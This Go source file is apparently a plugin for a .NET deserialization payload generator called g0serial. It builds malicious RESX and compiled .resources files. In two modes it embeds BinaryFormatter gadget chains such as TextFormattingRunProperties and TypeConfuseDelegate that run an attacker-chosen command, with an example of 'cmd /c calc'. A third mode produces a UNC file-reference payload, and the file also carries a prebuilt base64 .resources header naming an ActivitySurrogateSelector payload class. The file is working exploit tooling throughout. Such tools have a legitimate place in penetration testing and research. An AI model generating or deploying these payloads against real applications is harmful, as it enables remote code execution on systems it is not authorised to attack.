package plugin

import (
	"encoding/base64"
	"flag"
	"fmt"
	"io"
	"os"
	"strings"

	"g0serial/internal/escape"
	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func init() { Register(&Resx{}) }

// resx
type Resx struct{}

func (*Resx) Name() string { return "Resx" }

func (*Resx) Description() string { return "Generates RESX and .RESOURCES files" }

func (*Resx) Help() string {
	return `Plugin: Resx — Generates RESX and .RESOURCES files

Options:
  -M, --mode=MODE      indirect_resx_file | binaryformatter | CompiledDotResources
  -c, --command=CMD    command for binaryformatter / CompiledDotResources
  -g, --gadget=NAME    gadget for binaryformatter (default: TextFormattingRunProperties)
  -F, --file=PATH      UNC path for indirect_resx_file
      --of, --outputfile=PATH   output .resources file (default: payload.resources)
      --minify         minify the XML

Example:
  g0serial -p Resx -M binaryformatter -c "cmd /c calc" -g TypeConfuseDelegate
`
}

const resxTemplate = `<root>
 <xsd:schema id="root" xmlns="" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:msdata="urn:schemas-microsoft-com:xml-msdata">
 <xsd:import namespace="http://www.w3.org/XML/1998/namespace" />
 <xsd:element name="root" msdata:IsDataSet="true">
 <xsd:complexType>
 <xsd:choice maxOccurs="unbounded">
 <xsd:element name="metadata">
 <xsd:complexType>
 <xsd:sequence>
 <xsd:element name="value" type="xsd:string" minOccurs="0" />
 </xsd:sequence>
 <xsd:attribute name="name" use="required" type="xsd:string" />
 <xsd:attribute name="type" type="xsd:string" />
 <xsd:attribute name="mimetype" type="xsd:string" />
 <xsd:attribute ref="xml:space" />
 </xsd:complexType>
 </xsd:element>
 <xsd:element name="assembly">
 <xsd:complexType>
 <xsd:attribute name="alias" type="xsd:string" />
 <xsd:attribute name="name" type="xsd:string" />
 </xsd:complexType>
 </xsd:element>
 <xsd:element name="data">
 <xsd:complexType>
 <xsd:sequence>
 <xsd:element name="value" type="xsd:string" minOccurs="0" msdata:Ordinal="1" />
 <xsd:element name="comment" type="xsd:string" minOccurs="0" msdata:Ordinal="2" />
 </xsd:sequence>
 <xsd:attribute name="name" type="xsd:string" use="required" msdata:Ordinal="1" />
 <xsd:attribute name="type" type="xsd:string" msdata:Ordinal="3" />
 <xsd:attribute name="mimetype" type="xsd:string" msdata:Ordinal="4" />
 <xsd:attribute ref="xml:space" />
 </xsd:complexType>
 </xsd:element>
 <xsd:element name="resheader">
 <xsd:complexType>
 <xsd:sequence>
 <xsd:element name="value" type="xsd:string" minOccurs="0" msdata:Ordinal="1" />
 </xsd:sequence>
 <xsd:attribute name="name" type="xsd:string" use="required" />
 </xsd:complexType>
 </xsd:element>
 </xsd:choice>
 </xsd:complexType>
 </xsd:element>
 </xsd:schema>
 <resheader name="resmimetype">
 <value>text/microsoft-resx</value>
 </resheader>
 <resheader name="version">
 <value>2.0</value>
 </resheader>
 <resheader name="reader">
 <value>System.Resources.ResXResourceReader, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089</value>
 </resheader>
 <resheader name="writer">
 <value>System.Resources.ResXResourceWriter, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089</value>
 </resheader>
 <assembly alias="System.Windows.Forms" name="System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" />

<data name="x" %s>
 <value>%s</value>
 </data>
</root>`

// cabecera fija
const resourcesHeader = "zsrvvgEAAACRAAAAbFN5c3RlbS5SZXNvdXJjZXMuUmVzb3VyY2VSZWFkZXIsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OSNTeXN0ZW0uUmVzb3VyY2VzLlJ1bnRpbWVSZXNvdXJjZVNldAIAAAABAAAAAQAAAHpTeXN0ZW0uV2luZG93cy5Gb3Jtcy5BeEhvc3QrU3RhdGUsIFN5c3RlbS5XaW5kb3dzLkZvcm1zLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OVBBRFCCIAusAAAAAIsBAABSQQBjAHQAaQB2AGkAdAB5AFMAdQByAHIAbwBnAGEAdABlAFMAZQBsAGUAYwB0AG8AcgBGAHIAbwBtAEYAaQBsAGUAXwBQAGEAeQBsAG8AYQBkAAAAAABA"

func (p *Resx) Build(args []string, opts spec.Options) ([]byte, error) {
	var mode, command, gadgetName, file, outputfile string
	var minify bool
	fs := flag.NewFlagSet("Resx", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.StringVar(&mode, "M", "", "mode")
	fs.StringVar(&mode, "mode", "", "mode")
	fs.StringVar(&command, "c", "", "command")
	fs.StringVar(&command, "command", "", "command")
	fs.StringVar(&gadgetName, "g", "TextFormattingRunProperties", "gadget")
	fs.StringVar(&gadgetName, "gadget", "TextFormattingRunProperties", "gadget")
	fs.StringVar(&file, "F", "", "file")
	fs.StringVar(&file, "file", "", "file")
	fs.StringVar(&outputfile, "of", "payload.resources", "output file")
	fs.StringVar(&outputfile, "outputfile", "payload.resources", "output file")
	fs.BoolVar(&minify, "minify", false, "minify")
	if err := fs.Parse(args); err != nil {
		return nil, err
	}
	if gadgetName == "" {
		gadgetName = "TextFormattingRunProperties"
	}

	var mtype, value string
	switch strings.ToLower(mode) {
	case "indirect_resx_file":
		if file == "" {
			return nil, fmt.Errorf("indirect_resx_file needs --file")
		}
		mtype = `type="System.Resources.ResXFileRef"`
		value = file + "; System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"

	case "binaryformatter", "compileddotresources":
		if command == "" {
			return nil, fmt.Errorf("%s needs --command", mode)
		}
		g, err := gadget.MustGet(gadgetName)
		if err != nil {
			return nil, err
		}
		if !gadget.Supports(g, spec.FormatterBinaryFormatter) {
			return nil, fmt.Errorf("gadget %s does not support BinaryFormatter", gadgetName)
		}
		node, err := g.Build(spec.FormatterBinaryFormatter, spec.SplitCommand(command, false), opts)
		if err != nil {
			return nil, err
		}
		f, err := formatter.MustGet("BinaryFormatter")
		if err != nil {
			return nil, err
		}
		payload, err := f.Serialize(node, opts)
		if err != nil {
			return nil, err
		}
		if strings.EqualFold(mode, "binaryformatter") {
			mtype = `mimetype="application/x-microsoft.net.object.binary.base64"`
			value = base64.StdEncoding.EncodeToString(payload)
		} else {
			header, err := base64.StdEncoding.DecodeString(resourcesHeader)
			if err != nil {
				return nil, err
			}
			out := append(header, payload...)
			if err := os.WriteFile(outputfile, out, 0o644); err != nil {
				return nil, err
			}
			msg := "The Resources output file has been written: " + outputfile
			return []byte(msg), nil
		}

	case "soapformatter":
		return nil, fmt.Errorf("SoapFormatter mode needs ActivitySurrogateSelector, which is not implemented yet")

	default:
		return nil, fmt.Errorf("invalid mode %q", mode)
	}

	payload := fmt.Sprintf(resxTemplate, mtype, escape.XMLText(value))
	if opts.Minify || minify {
		payload = escape.MinifyXML(payload)
	}
	return []byte(payload), nil
}
